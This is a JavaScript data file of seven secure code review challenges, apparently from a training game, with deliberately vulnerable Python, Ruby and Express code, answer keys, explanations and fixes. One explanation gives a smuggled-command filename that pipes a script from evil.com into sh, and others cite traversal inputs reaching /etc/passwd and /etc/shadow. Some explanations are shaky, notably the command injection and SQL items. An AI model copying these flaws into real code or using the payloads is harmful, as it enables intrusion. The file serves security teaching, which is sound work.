const CHALLENGES_D12 = [
  // Day 12: Multi-Vuln Review (complex code)
  // ============================================================

  {
    id: "d12_01",
    day: 12,
    order: 1,
    title: "User Profile API",
    language: "python",
    difficulty: 4,
    category: "multi-vuln",
    code: `from flask import Flask, request, jsonify
from models import db, User
import logging

app = Flask(__name__)
logger = logging.getLogger(__name__)

@app.route("/api/users/<user_id>", methods=["GET", "PUT"])
def user_profile(user_id):
    user = User.query.get(user_id)
    if not user:
        return jsonify({"error": "User not found"}), 404

    if request.method == "GET":
        return jsonify({
            "id": user.id,
            "name": user.name,
            "email": user.email,
            "role": user.role,
            "password_hash": user.password_hash,
            "api_key": user.api_key
        })

    # PUT: update profile
    data = request.get_json()
    for key, value in data.items():
        setattr(user, key, value)
    db.session.commit()

    logger.info(f"User {user_id} updated profile: {data}")
    return jsonify({"status": "updated"})`,
    vulnerableLine: 26,
    options: [
      { text: "Mass Assignment (setattr loop)", correct: true },
      { text: "Information Disclosure (password_hash)", correct: false },
      { text: "SQL Injection", correct: false },
      { text: "Broken Access Control (no auth check)", correct: false }
    ],
    explanation: "The PUT handler uses setattr() in a loop over all user-supplied keys, allowing an attacker to modify ANY model attribute — including role, password_hash, is_admin, etc. This is a textbook mass assignment vulnerability. Note: there are multiple issues here (password_hash in GET response, no auth, logging sensitive data), but the mass assignment is the most critical — it gives an attacker full control of any user record.",
    inputTrace: "request.get_json() → for key, value in data.items() → setattr(user, key, value) — every key in the JSON body is set as an attribute on the User model, with no whitelist",
    trap: "This code has FOUR vulnerabilities: (1) mass assignment via setattr, (2) password_hash and api_key exposed in GET, (3) no authentication/authorization, (4) sensitive data logged via f-string. In a real code review, the mass assignment is the highest severity because it gives an attacker privilege escalation.",
    fix: `ALLOWED_FIELDS = {"name", "email", "bio", "avatar_url"}

@app.route("/api/users/<user_id>", methods=["GET", "PUT"])
@require_auth
def user_profile(user_id):
    if request.user.id != int(user_id) and request.user.role != "admin":
        return jsonify({"error": "Forbidden"}), 403

    user = User.query.get(user_id)
    if not user:
        return jsonify({"error": "User not found"}), 404

    if request.method == "GET":
        return jsonify({
            "id": user.id,
            "name": user.name,
            "email": user.email,
            "role": user.role,
        })

    data = request.get_json()
    for key, value in data.items():
        if key in ALLOWED_FIELDS:
            setattr(user, key, value)
    db.session.commit()
    return jsonify({"status": "updated"})`,
    filename: "user_profile",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Multiple vulnerabilities compound — each one may be medium severity alone but chain together for critical impact. <strong>Business impact:</strong> Attack chains: e.g., IDOR + XSS = stored XSS on any user's page. Real breaches often involve 2-3 chained vulnerabilities.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Write separate tests for each vulnerability class in the same code path. Chain tests: exploit vuln A, then use the result to exploit vuln B.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Defense in depth — multiple layers of validation. Security architecture reviews for critical flows. Threat modeling (STRIDE) to identify chaining opportunities before attackers do.</div>`,
  },

  {
    id: "d12_02",
    day: 12,
    order: 2,
    title: "Report Download Handler",
    language: "ruby",
    difficulty: 4,
    category: "multi-vuln",
    code: `class ReportsController < ApplicationController
  before_action :authenticate_user!

  def download
    report_name = params[:name]
    format = params[:format] || "pdf"

    # Build the file path
    base_dir = Rails.root.join("storage", "reports", current_user.organization_id.to_s)
    filename = "#{report_name}.#{format}"
    filepath = File.join(base_dir.to_s, filename)

    unless File.exist?(filepath)
      return render json: { error: "Report not found" }, status: :not_found
    end

    # Log the download for audit
    AuditLog.create!(
      user_id: current_user.id,
      action: "download_report",
      details: "Downloaded report: #{report_name}"
    )

    send_file filepath,
      filename: filename,
      type: Rack::Mime.mime_type(".#{format}")
  end
end`,
    vulnerableLine: 10,
    options: [
      { text: "Path Traversal via report name", correct: true },
      { text: "Information Disclosure", correct: false },
      { text: "Broken Access Control", correct: false },
      { text: "No vulnerability present", correct: false }
    ],
    explanation: "Both report_name and format come from user params and are interpolated into the file path without sanitization. An attacker can send name=../../etc/passwd&format='' or name=../other_org/secret&format=pdf to traverse out of the intended directory. The organization_id scoping provides a false sense of multi-tenancy security, but path traversal bypasses it entirely.",
    inputTrace: "params[:name] + params[:format] → string interpolation → File.join(base_dir, filename) → send_file — both path components are user-controlled, enabling directory traversal out of the org-scoped folder",
    trap: "The developer scoped the path by organization_id, added authentication, created an audit log, and used Rack's mime type detection. This feels like a security-conscious implementation with multi-tenancy isolation. But none of these measures validate the path components for directory traversal sequences.",
    fix: `def download
    report_name = params[:name]
    format = params[:format] || "pdf"

    # Reject path traversal characters
    if report_name.include?("..") || report_name.include?("/") || report_name.include?("\\\\")
      return render json: { error: "Invalid report name" }, status: :bad_request
    end

    allowed_formats = %w[pdf csv xlsx]
    unless allowed_formats.include?(format)
      return render json: { error: "Invalid format" }, status: :bad_request
    end

    base_dir = Rails.root.join("storage", "reports", current_user.organization_id.to_s)
    filepath = File.join(base_dir.to_s, "#{report_name}.#{format}")

    # Verify resolved path stays within base_dir
    real_path = File.realpath(filepath) rescue nil
    unless real_path&.start_with?(base_dir.to_s + "/")
      return render json: { error: "Access denied" }, status: :forbidden
    end

    send_file real_path, filename: File.basename(real_path)
  end`,
    filename: "reports_controller",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Multiple vulnerabilities compound — each one may be medium severity alone but chain together for critical impact. <strong>Business impact:</strong> Attack chains: e.g., IDOR + XSS = stored XSS on any user's page. Real breaches often involve 2-3 chained vulnerabilities.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Write separate tests for each vulnerability class in the same code path. Chain tests: exploit vuln A, then use the result to exploit vuln B.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Defense in depth — multiple layers of validation. Security architecture reviews for critical flows. Threat modeling (STRIDE) to identify chaining opportunities before attackers do.</div>`,
  },

  {
    id: "d12_03",
    day: 12,
    order: 3,
    title: "API Rate Limiter",
    language: "javascript",
    difficulty: 4,
    category: "multi-vuln",
    code: `const express = require('express');
const Redis = require('ioredis');
const redis = new Redis();

function rateLimiter(maxRequests, windowMs) {
  return async (req, res, next) => {
    const identifier = req.headers['x-forwarded-for'] || req.ip;
    const key = \`ratelimit:\${identifier}\`;

    try {
      const current = await redis.get(key);
      const count = parseInt(current) || 0;

      if (count >= maxRequests) {
        res.set('Retry-After', Math.ceil(windowMs / 1000));
        return res.status(429).json({ error: 'Rate limit exceeded' });
      }

      const pipeline = redis.pipeline();
      pipeline.incr(key);
      if (count === 0) {
        pipeline.expire(key, Math.ceil(windowMs / 1000));
      }
      await pipeline.exec();

      next();
    } catch (err) {
      // Don't block requests if Redis is down
      next();
    }
  };
}

module.exports = rateLimiter;`,
    vulnerableLine: 7,
    options: [
      { text: "Rate Limit Bypass via Header Spoofing", correct: true },
      { text: "Race Condition in Counter", correct: false },
      { text: "Denial of Service", correct: false },
      { text: "No vulnerability present", correct: false }
    ],
    explanation: "The rate limiter uses X-Forwarded-For as the identifier, which is a client-controlled header. An attacker can bypass the rate limit entirely by sending a different X-Forwarded-For value with each request. Additionally, the Redis error handling silently passes requests through (line 28), and there's a race condition between get and incr (though less severe).",
    inputTrace: "req.headers['x-forwarded-for'] → rate limit key → Redis lookup — the rate limit identifier is a client-controlled HTTP header, allowing unlimited requests with varying header values",
    trap: "X-Forwarded-For is commonly used for client IP identification behind a reverse proxy, so using it looks correct. The fail-open on Redis errors is a valid availability choice. The pipeline for atomic operations looks sophisticated. But X-Forwarded-For can be set by the client, and the proxy might append rather than replace it. The first value in the chain is not necessarily the real client.",
    fix: `function rateLimiter(maxRequests, windowMs) {
  return async (req, res, next) => {
    // Use the direct connection IP, not a spoofable header
    // If behind a trusted proxy, use req.ip with 'trust proxy' configured
    const identifier = req.ip; // Express uses 'trust proxy' setting
    const key = \`ratelimit:\${identifier}\`;

    try {
      // Atomic increment + TTL set
      const count = await redis.incr(key);
      if (count === 1) {
        await redis.expire(key, Math.ceil(windowMs / 1000));
      }

      if (count > maxRequests) {
        res.set('Retry-After', Math.ceil(windowMs / 1000));
        return res.status(429).json({ error: 'Rate limit exceeded' });
      }

      next();
    } catch (err) {
      // Fail closed: block requests if rate limiting is unavailable
      res.status(503).json({ error: 'Service temporarily unavailable' });
    }
  };
}`,
    filename: "rate_limiter",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Multiple vulnerabilities compound — each one may be medium severity alone but chain together for critical impact. <strong>Business impact:</strong> Attack chains: e.g., IDOR + XSS = stored XSS on any user's page. Real breaches often involve 2-3 chained vulnerabilities.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Write separate tests for each vulnerability class in the same code path. Chain tests: exploit vuln A, then use the result to exploit vuln B.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Defense in depth — multiple layers of validation. Security architecture reviews for critical flows. Threat modeling (STRIDE) to identify chaining opportunities before attackers do.</div>`,
  },

  {
    id: "d12_04",
    day: 12,
    order: 4,
    title: "File Processing Pipeline",
    language: "python",
    difficulty: 4,
    category: "multi-vuln",
    code: `import os
import subprocess
import tempfile
from flask import Flask, request, jsonify
from werkzeug.utils import secure_filename

app = Flask(__name__)
UPLOAD_DIR = "/var/app/uploads"

@app.route("/api/files/process", methods=["POST"])
def process_file():
    file = request.files.get("document")
    if not file:
        return jsonify({"error": "No file provided"}), 400

    filename = secure_filename(file.filename)
    if not filename:
        return jsonify({"error": "Invalid filename"}), 400

    filepath = os.path.join(UPLOAD_DIR, filename)
    file.save(filepath)

    # Convert to text using system utility
    output_path = filepath.rsplit(".", 1)[0] + ".txt"
    cmd = f"textract {filepath} > {output_path}"
    subprocess.run(cmd, shell=True, timeout=30)

    with open(output_path) as f:
        content = f.read()

    # Cleanup
    os.unlink(filepath)
    os.unlink(output_path)

    return jsonify({"content": content, "chars": len(content)})`,
    vulnerableLine: 26,
    options: [
      { text: "Command Injection via shell=True", correct: true },
      { text: "Path Traversal", correct: false },
      { text: "Unsafe File Upload", correct: false },
      { text: "Information Disclosure", correct: false }
    ],
    explanation: "Despite using secure_filename(), the filename is then used in an f-string passed to subprocess.run with shell=True. While secure_filename strips most dangerous characters, it still allows dots and dashes. A file named 'report.pdf; curl evil.com/shell.sh | sh;.pdf' would be sanitized, but a filename like 'a.pdf' could be followed by a race where another file is placed at the path. More directly: the shell=True + f-string pattern is itself the vulnerability — it treats the constructed string as a shell command, and filepath could contain shell metacharacters if the upload directory is ever user-influenced.",
    inputTrace: "file.filename → secure_filename() → os.path.join() → f-string → subprocess.run(shell=True) — filename flows into a shell command string; secure_filename helps but shell=True with string interpolation is fundamentally unsafe",
    trap: "The developer used secure_filename() (a Werkzeug security utility) which feels like proper protection. The timeout on subprocess is also a good practice. But the shell=True with f-string interpolation is a command injection pattern regardless of filename sanitization — if UPLOAD_DIR or any other component contains shell metacharacters, it's exploitable.",
    fix: `# Never use shell=True with user-influenced paths
    output_path = filepath.rsplit(".", 1)[0] + ".txt"
    with open(output_path, "w") as outf:
        subprocess.run(
            ["textract", filepath],
            stdout=outf,
            timeout=30,
            check=True
        )`,
    filename: "file_processor",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Multiple vulnerabilities compound — each one may be medium severity alone but chain together for critical impact. <strong>Business impact:</strong> Attack chains: e.g., IDOR + XSS = stored XSS on any user's page. Real breaches often involve 2-3 chained vulnerabilities.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Write separate tests for each vulnerability class in the same code path. Chain tests: exploit vuln A, then use the result to exploit vuln B.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Defense in depth — multiple layers of validation. Security architecture reviews for critical flows. Threat modeling (STRIDE) to identify chaining opportunities before attackers do.</div>`,
  },

  {
    id: "d12_05",
    day: 12,
    order: 5,
    title: "Admin Dashboard API",
    language: "ruby",
    difficulty: 4,
    category: "multi-vuln",
    code: `class Admin::DashboardController < ApplicationController
  before_action :authenticate_user!
  before_action :require_admin

  def metrics
    period = params[:period] || "30d"
    metric_type = params[:type] || "signups"

    # Parse the period (e.g., "30d", "7d", "90d")
    days = period.scan(/\\d+/).first.to_i
    days = 30 if days <= 0 || days > 365

    query = case metric_type
    when "signups"
      "SELECT date_trunc('day', created_at) as day, count(*) FROM users " \\
      "WHERE created_at > NOW() - INTERVAL '#{days} days' GROUP BY 1 ORDER BY 1"
    when "revenue"
      "SELECT date_trunc('day', created_at) as day, sum(amount) FROM payments " \\
      "WHERE created_at > NOW() - INTERVAL '#{days} days' GROUP BY 1 ORDER BY 1"
    else
      return render json: { error: "Unknown metric" }, status: :bad_request
    end

    results = ActiveRecord::Base.connection.execute(query)
    render json: { data: results.to_a }
  end

  private

  def require_admin
    head :forbidden unless current_user.admin?
  end
end`,
    vulnerableLine: 15,
    options: [
      { text: "SQL Injection via string interpolation", correct: true },
      { text: "Broken Access Control", correct: false },
      { text: "Information Disclosure", correct: false },
      { text: "No vulnerability present", correct: false }
    ],
    explanation: "The 'days' variable is interpolated directly into the SQL query string. While the developer sanitized it to an integer with .to_i (which prevents most injection), the string interpolation pattern is itself a SQL injection risk in the codebase. If a future developer adds another parameter without .to_i, the pattern invites injection. More importantly, the metric_type case statement controls which TABLE is queried, but raw SQL with connection.execute bypasses all ActiveRecord protections.",
    inputTrace: "params[:period] → .scan(/\\d+/).first.to_i → string interpolation into SQL → ActiveRecord::Base.connection.execute() — integer interpolation into raw SQL; .to_i mitigates this instance but the pattern is dangerous",
    trap: "The endpoint has admin-only access control, input validation on the period, a whitelist for metric types, and bounds checking on days. It looks well-defended. The .to_i conversion makes the specific interpolation safe (integers can't contain SQL). But using string interpolation with raw SQL is a vulnerability pattern — it's one missed .to_i away from being exploitable, and code review should flag the pattern, not just the current instance.",
    fix: `def metrics
    period = params[:period] || "30d"
    metric_type = params[:type] || "signups"

    days = period.scan(/\\d+/).first.to_i
    days = 30 if days <= 0 || days > 365

    table, aggregate = case metric_type
    when "signups" then ["users", "count(*)"]
    when "revenue" then ["payments", "sum(amount)"]
    else
      return render json: { error: "Unknown metric" }, status: :bad_request
    end

    results = ActiveRecord::Base.connection.exec_query(
      "SELECT date_trunc('day', created_at) as day, #{aggregate} " \\
      "FROM #{table} WHERE created_at > NOW() - INTERVAL $1 GROUP BY 1 ORDER BY 1",
      "metrics",
      [ActiveRecord::Relation::QueryAttribute.new("interval", "#{days} days", ActiveRecord::Type::String.new)]
    )
    render json: { data: results.to_a }
  end`,
    filename: "admin_dashboard",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Multiple vulnerabilities compound — each one may be medium severity alone but chain together for critical impact. <strong>Business impact:</strong> Attack chains: e.g., IDOR + XSS = stored XSS on any user's page. Real breaches often involve 2-3 chained vulnerabilities.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Write separate tests for each vulnerability class in the same code path. Chain tests: exploit vuln A, then use the result to exploit vuln B.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Defense in depth — multiple layers of validation. Security architecture reviews for critical flows. Threat modeling (STRIDE) to identify chaining opportunities before attackers do.</div>`,
  },

  {
    id: "d12_06",
    day: 12,
    order: 6,
    title: "Invitation System",
    language: "javascript",
    difficulty: 4,
    category: "multi-vuln",
    code: `const express = require('express');
const crypto = require('crypto');
const router = express.Router();
const db = require('../db');
const mailer = require('../mailer');

router.post('/api/invitations', async (req, res) => {
  const { email, role, teamId } = req.body;
  const inviterId = req.user.id;

  // Generate invitation token
  const token = crypto.randomBytes(16).toString('hex');
  const expiresAt = new Date(Date.now() + 7 * 24 * 60 * 60 * 1000);

  await db.query(
    'INSERT INTO invitations (email, role, team_id, token, inviter_id, expires_at) VALUES ($1, $2, $3, $4, $5, $6)',
    [email, role, teamId, token, inviterId, expiresAt]
  );

  const inviteUrl = \`\${req.protocol}://\${req.headers.host}/invite/\${token}\`;

  await mailer.send({
    to: email,
    subject: 'You\\'ve been invited!',
    html: \`<p>You've been invited to join the team.</p>
           <p>Role: \${role}</p>
           <p><a href="\${inviteUrl}">Accept Invitation</a></p>\`
  });

  res.json({ status: 'sent', token });
});

module.exports = router;`,
    vulnerableLine: 8,
    options: [
      { text: "Privilege Escalation (user-specified role)", correct: true },
      { text: "SQL Injection", correct: false },
      { text: "Cross-Site Scripting in Email", correct: false },
      { text: "Information Disclosure (token in response)", correct: false }
    ],
    explanation: "The 'role' comes directly from the request body with no authorization check. Any authenticated user can invite someone with role='admin' or 'owner'. The endpoint doesn't verify that the inviter has permission to grant the specified role. Additionally, the token is returned in the response (line 30), the role is injected into HTML email without encoding, and req.headers.host is user-controlled (host header injection).",
    inputTrace: "req.body.role → stored in DB as invitation role → used to assign role on acceptance — any user can specify any role for the invitation, including admin/owner",
    trap: "The code uses parameterized queries, generates strong random tokens, and sets an expiration. It looks like a solid invitation system. But there's no check that the inviter is AUTHORIZED to grant the role they specified. A regular user can create admin invitations.",
    fix: `router.post('/api/invitations', async (req, res) => {
  const { email, role, teamId } = req.body;
  const inviterId = req.user.id;

  // Check inviter's permission to grant this role
  const allowedRoles = await getGrantableRoles(inviterId, teamId);
  if (!allowedRoles.includes(role)) {
    return res.status(403).json({ error: 'Cannot invite with this role' });
  }

  const token = crypto.randomBytes(32).toString('hex');
  // ... rest of logic, but DON'T return token in response
  res.json({ status: 'sent' });
});`,
    filename: "invitations_router",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Multiple vulnerabilities compound — each one may be medium severity alone but chain together for critical impact. <strong>Business impact:</strong> Attack chains: e.g., IDOR + XSS = stored XSS on any user's page. Real breaches often involve 2-3 chained vulnerabilities.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Write separate tests for each vulnerability class in the same code path. Chain tests: exploit vuln A, then use the result to exploit vuln B.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Defense in depth — multiple layers of validation. Security architecture reviews for critical flows. Threat modeling (STRIDE) to identify chaining opportunities before attackers do.</div>`,
  },

  {
    id: "d12_07",
    day: 12,
    order: 7,
    title: "Log Search Service",
    language: "python",
    difficulty: 4,
    category: "multi-vuln",
    code: `import re
import subprocess
from flask import Flask, request, jsonify

app = Flask(__name__)
LOG_DIR = "/var/log/application"

@app.route("/api/logs/search", methods=["POST"])
def search_logs():
    """Search application logs with grep."""
    query = request.json.get("query", "")
    log_file = request.json.get("file", "app.log")
    max_lines = request.json.get("max_lines", 100)

    if not query:
        return jsonify({"error": "Query required"}), 400

    # Sanitize the query — remove shell metacharacters
    safe_query = re.sub(r'[;&|$\`\\\\]', '', query)

    filepath = f"{LOG_DIR}/{log_file}"

    result = subprocess.run(
        ["grep", "-i", "-m", str(max_lines), safe_query, filepath],
        capture_output=True,
        text=True,
        timeout=10
    )

    return jsonify({
        "matches": result.stdout.strip().split("\\n") if result.stdout else [],
        "count": result.stdout.count("\\n") if result.stdout else 0
    })`,
    vulnerableLine: 23,
    options: [
      { text: "Path Traversal via log_file parameter", correct: true },
      { text: "Command Injection via query", correct: false },
      { text: "Information Disclosure", correct: false },
      { text: "Regular Expression Denial of Service", correct: false }
    ],
    explanation: "The log_file parameter is user-controlled and interpolated directly into the filepath without validation. An attacker can send file=../../etc/shadow to read arbitrary system files via grep. The developer focused on sanitizing the query parameter (and even uses subprocess without shell=True, avoiding command injection) but completely overlooked the file path.",
    inputTrace: "request.json['file'] → f-string filepath → subprocess.run(['grep', ..., filepath]) — user-controlled filename allows reading any file on the system through grep",
    trap: "The developer showed good security awareness: sanitizing the grep query, using subprocess with an argument list (not shell=True), adding a timeout, and limiting output lines. All attention went to the query parameter. But the file parameter — which looks like a simple config choice — is the actual attack vector.",
    fix: `import os

ALLOWED_LOG_FILES = {"app.log", "error.log", "access.log", "worker.log"}

@app.route("/api/logs/search", methods=["POST"])
def search_logs():
    query = request.json.get("query", "")
    log_file = request.json.get("file", "app.log")

    if not query:
        return jsonify({"error": "Query required"}), 400

    # Whitelist allowed log files
    if log_file not in ALLOWED_LOG_FILES:
        return jsonify({"error": "Invalid log file"}), 400

    filepath = os.path.join(LOG_DIR, log_file)
    real_path = os.path.realpath(filepath)
    if not real_path.startswith(os.path.realpath(LOG_DIR)):
        return jsonify({"error": "Access denied"}), 403

    # ... rest of grep logic`,
    filename: "log_search",
    impact: `<div class="impact-highlight"><strong>Exploitability:</strong> Multiple vulnerabilities compound — each one may be medium severity alone but chain together for critical impact. <strong>Business impact:</strong> Attack chains: e.g., IDOR + XSS = stored XSS on any user's page. Real breaches often involve 2-3 chained vulnerabilities.</div>`,
    prevention: `<div class="prevention-item"><strong>Test:</strong> Write separate tests for each vulnerability class in the same code path. Chain tests: exploit vuln A, then use the result to exploit vuln B.</div><div class="prevention-item"><strong>Prevention at scale:</strong> Defense in depth — multiple layers of validation. Security architecture reviews for critical flows. Threat modeling (STRIDE) to identify chaining opportunities before attackers do.</div>`,
  },

  // ============================================================
];
